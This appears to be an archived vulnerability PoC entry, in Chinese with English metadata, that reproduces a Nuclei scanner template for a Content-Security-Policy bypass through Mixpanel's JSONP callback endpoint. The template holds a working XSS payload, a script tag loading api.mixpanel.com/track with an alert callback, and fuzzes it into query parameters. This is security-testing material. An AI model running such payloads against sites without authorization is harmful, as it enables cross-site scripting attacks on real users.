---
title: 'mixpanel-api-csp-bypass: Content-Security-Policy Bypass - Mixpanel API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: mixpanel api csp bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/mixpanel-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/C9y89EXriLlwXAmM2YP9kyvEO6chEDokygHD1muGgv_3y7xfwEs_wMJKe7kc77qRWKs4mRrRNFkGMk9GjhsG9sJJXRsH5pRHb6IIvq2PWcD1Q9qPU9g
references:
- https://github.com/jonashaag/content-security-policy-rules/blob/master/mixpanel.md
- https://stackoverflow.com/questions/15837450/content-security-policy-cannot-load-mixpanel-in-chrome-extension
- https://github.com/mixpanel/mixpanel-js/issues/234
- https://docs.mixpanel.com/docs/tracking-methods/sdks/javascript
- https://docs.mixpanel.com/docs/tracking-best-practices/debugging
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://portswigger.net/research/bypassing-csp-with-policy-injection
- https://github.com/Ruulian/CSPass/blob/master/cspass.py
---

# mixpanel-api-csp-bypass: Content-Security-Policy Bypass - Mixpanel API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/C9y89EXriLlwXAmM2YP9kyvEO6chEDokygHD1muGgv_3y7xfwEs_wMJKe7kc77qRWKs4mRrRNFkGMk9GjhsG9sJJXRsH5pRHb6IIvq2PWcD1Q9qPU9g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：mixpanel api csp bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: mixpanel-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Mixpanel API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,mixpanel-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "mixpanel.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: mixpanel_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.mixpanel.com/track/?callback=alert(1337)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "mixpanel_api_csp_xss == true"
# digest: 4a0a0047304502201b17345074a95053ee51667004c5156a0975416415ca5e454915e1ed313922bc022100d2e32865008ef61c7e964e6d77369782e0b5616e2902ae4d3fbb441f7e63806f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mixpanel-api-csp-bypass-content-security-policy-bypass-mixpanel-api.yaml`](../../pocs/2025/2025_mixpanel-api-csp-bypass-content-security-policy-bypass-mixpanel-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/mixpanel-api-csp-bypass.yaml
- https://github.com/jonashaag/content-security-policy-rules/blob/master/mixpanel.md
- https://stackoverflow.com/questions/15837450/content-security-policy-cannot-load-mixpanel-in-chrome-extension
- https://github.com/mixpanel/mixpanel-js/issues/234
- https://docs.mixpanel.com/docs/tracking-methods/sdks/javascript
- https://docs.mixpanel.com/docs/tracking-best-practices/debugging
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://portswigger.net/research/bypassing-csp-with-policy-injection
- https://github.com/Ruulian/CSPass/blob/master/cspass.py
